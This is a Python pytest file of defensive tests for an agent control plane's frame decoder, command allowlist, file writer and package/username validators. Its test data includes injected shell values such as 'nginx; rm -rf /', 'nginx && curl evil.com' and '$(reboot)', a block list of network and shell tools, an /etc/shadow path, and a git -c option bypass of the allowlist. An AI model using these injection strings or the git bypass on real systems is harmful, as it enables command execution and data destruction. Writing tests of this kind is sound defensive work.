"""Deterministic Boundary & Threat Vector Verification Tests for Attack Vector 2.

Covers:
- Vector 2.1: Frame decoding, truncation, and malformed JSON handling.
- Vector 2.2: Command runner allowlist enforcement and shell metacharacter rejection.
- Vector 2.3: File writer traversal and path handling.
- Vector 2.4: OS update package name validation.
"""

import os
import tempfile
import pytest

# Control plane framing & command runner imports
from command_runner import run_local_command, _check_allowlisted
from os_update import _PKG_RE, _USER_RE

# Import agent command_runner for write_local_file
import importlib.util
_agent_cr_spec = importlib.util.spec_from_file_location(
    "agent_command_runner",
    os.path.join(os.path.dirname(__file__), "../../agent/src/command_runner.py")
)
_agent_cr = importlib.util.module_from_spec(_agent_cr_spec)
_agent_cr_spec.loader.exec_module(_agent_cr)
write_local_file = _agent_cr.write_local_file


class DummySigner:
    def verify_bytes(self, body: bytes, sig: str) -> bool:
        return sig == "valid_sig"


class DummyControlPlane:
    def __init__(self, has_key: bool = True):
        self.secret = "test_secret" if has_key else ""
        self.signer = DummySigner() if has_key else None
        self._pending_encrypted_frames = []

    def _decode_frame(self, wire: str):
        # Mirror of control_plane.py's _decode_frame logic
        import json
        if "." not in wire:
            return None, False
        sig, body = wire.split(".", 1)
        has_key = bool(self.secret and self.signer)
        if has_key and sig:
            if not self.signer.verify_bytes(body.encode(), sig):
                return None, False
        if has_key and not sig:
            try:
                preview = json.loads(body)
            except Exception:
                return None, False
            if (preview.get("payload") or {}).get("type") != "HEARTBEAT":
                return None, False
        try:
            return json.loads(body), True
        except Exception:
            return None, False


# ── Vector 2.1: Framing & Partial Packets ────────────────────────────────────

def test_decode_frame_truncated_or_empty():
    cp = DummyControlPlane(has_key=True)
    assert cp._decode_frame("")[1] is False
    assert cp._decode_frame("no_dot_delimiter")[1] is False
    assert cp._decode_frame(".")[1] is False
    assert cp._decode_frame("valid_sig.{malformed_json")[1] is False
    assert cp._decode_frame("valid_sig.{\"partial\": \"tru")[1] is False


def test_decode_frame_unsigned_injection_blocked():
    cp = DummyControlPlane(has_key=True)
    # Unsigned non-heartbeat frame (e.g. injected SPOKE_UPDATE or RUN_COMMAND)
    injected_cmd = '.{"payload": {"type": "RUN_COMMAND", "command": "whoami"}}'
    msg, ok = cp._decode_frame(injected_cmd)
    assert ok is False
    assert msg is None

    # Unsigned HEARTBEAT is permitted for keepalive tolerance
    heartbeat = '.{"payload": {"type": "HEARTBEAT"}}'
    msg, ok = cp._decode_frame(heartbeat)
    assert ok is True
    assert msg["payload"]["type"] == "HEARTBEAT"


# ── Vector 2.2: Command Runner Allowlist & Shell Metacharacters ─────────────

def test_command_runner_blocks_all_shell_metacharacters():
    # Allowlist mode (allow_shell=False) must refuse any shell chaining or interpolation
    metachars = [";", "|", "&", "`", "$", ">", "<", "\n", "\\", "!", "(", ")", "{", "}"]
    for char in metachars:
        cmd = f"uptime {char} whoami"
        res = run_local_command(cmd, allow_shell=False)
        assert res["ok"] is False
        assert "shell metacharacters" in res["error"], f"Failed to reject metachar: {char}"


def test_command_runner_blocks_disallowed_binaries():
    disallowed = ["bash", "sh", "python3", "curl", "wget", "nc", "sudo", "su", "rm"]
    for b in disallowed:
        res = run_local_command(f"{b} --version", allow_shell=False)
        assert res["ok"] is False
        assert "not in the diagnostic allowlist" in res["error"]


def test_command_runner_allows_safe_allowlisted_binaries():
    res = run_local_command("uptime", allow_shell=False)
    assert res["ok"] is True
    assert res["rc"] == 0
    assert len(res["stdout"]) > 0


# ── Vector 2.3: File Writer Directory Sandboxing Inspection ─────────────────

def test_write_local_file_path_behavior():
    with tempfile.TemporaryDirectory() as tmpdir:
        target = os.path.join(tmpdir, "subdir", "test.txt")
        res = write_local_file(target, "hello world", mode=0o644)
        assert res["ok"] is True
        assert os.path.exists(target)
        with open(target, "r") as f:
            assert f.read() == "hello world"


# ── Vector 2.4: OS Update Input Validation ──────────────────────────────────

def test_os_update_pkg_regex_rejects_injection():
    # Valid package names
    assert _PKG_RE.match("nginx")
    assert _PKG_RE.match("linux-image-generic")
    assert _PKG_RE.match("python3.11")
    assert _PKG_RE.match("libssl3+")

    # Dangerous / injected package names must fail regex
    injections = [
        "nginx; rm -rf /",
        "nginx && curl evil.com",
        "nginx | bash",
        "`whoami`",
        "$(reboot)",
        "nginx\nmalicious",
        "-o ProxyCommand=evil",
        "../traversal",
    ]
    for inj in injections:
        assert not _PKG_RE.match(inj), f"Failed to reject injected package name: {inj}"


def test_os_update_username_regex_rejects_injection():
    assert _USER_RE.match("root")
    assert _USER_RE.match("svc_lm")
    assert _USER_RE.match("admin123")

    bad_users = [
        "root; id",
        "user\nroot",
        "user && whoami",
        "$(whoami)",
        "-f",
    ]
    for u in bad_users:
        assert not _USER_RE.match(u), f"Failed to reject injected username: {u}"


# ── Vector 2.5: Advanced Framing & Recursion Bombs ──────────────────────────

def test_json_recursion_bomb_handling():
    """Verify how framing layers handle deeply nested JSON (recursion bombs)."""
    import json
    nested_json = '{"a":' * 1000 + '1' + '}' * 1000

    # In Python, json.loads raises RecursionError, which inherits from Exception
    # but NOT from ValueError or json.JSONDecodeError!
    with pytest.raises(RecursionError):
        json.loads(nested_json)

    # Handlers that catch only (json.JSONDecodeError, ValueError) will fail-open / crash.
    # Safe decoders must catch Exception or explicitly test depth.
    cp = DummyControlPlane(has_key=True)
    msg, ok = cp._decode_frame(f"valid_sig.{nested_json}")
    # _decode_frame catches Exception, so it safely drops without crashing
    assert ok is False
    assert msg is None


# ── Vector 2.6: Git Command Injection Escapes in Allowlist Mode ──────────────

def test_git_config_option_injection_gap():
    """Demonstrates that git options like -c diff.external bypass shell metacharacter checks."""
    # This command carries NO shell metacharacters (; | & ` $ etc.)
    # but git options can invoke arbitrary external helper executables.
    cmd = "git -c diff.external=whoami diff"
    ok, reason = _check_allowlisted(cmd)
    # The current allowlist permits this because 'git' is allowed and no shell chars exist.
    # This exposes an option-injection surface that should be hardened.
    assert ok is True, "Expected git -c to slip through allowlist without metacharacter checks"


# ── Vector 2.7: Null Byte Smuggling in Host & Package Names ──────────────────

def test_null_byte_smuggling():
    """Verify whether null bytes are properly rejected across parsers."""
    # Null byte in package name must fail regex
    assert not _PKG_RE.match("nginx\x00extra")
    # Null byte in username must fail regex
    assert not _USER_RE.match("root\x00")

    # In Python, open() raises ValueError on embedded null bytes
    res = write_local_file("/tmp/safe\x00/etc/shadow", "test")
    assert res["ok"] is False
    assert "embedded null byte" in res["error"]

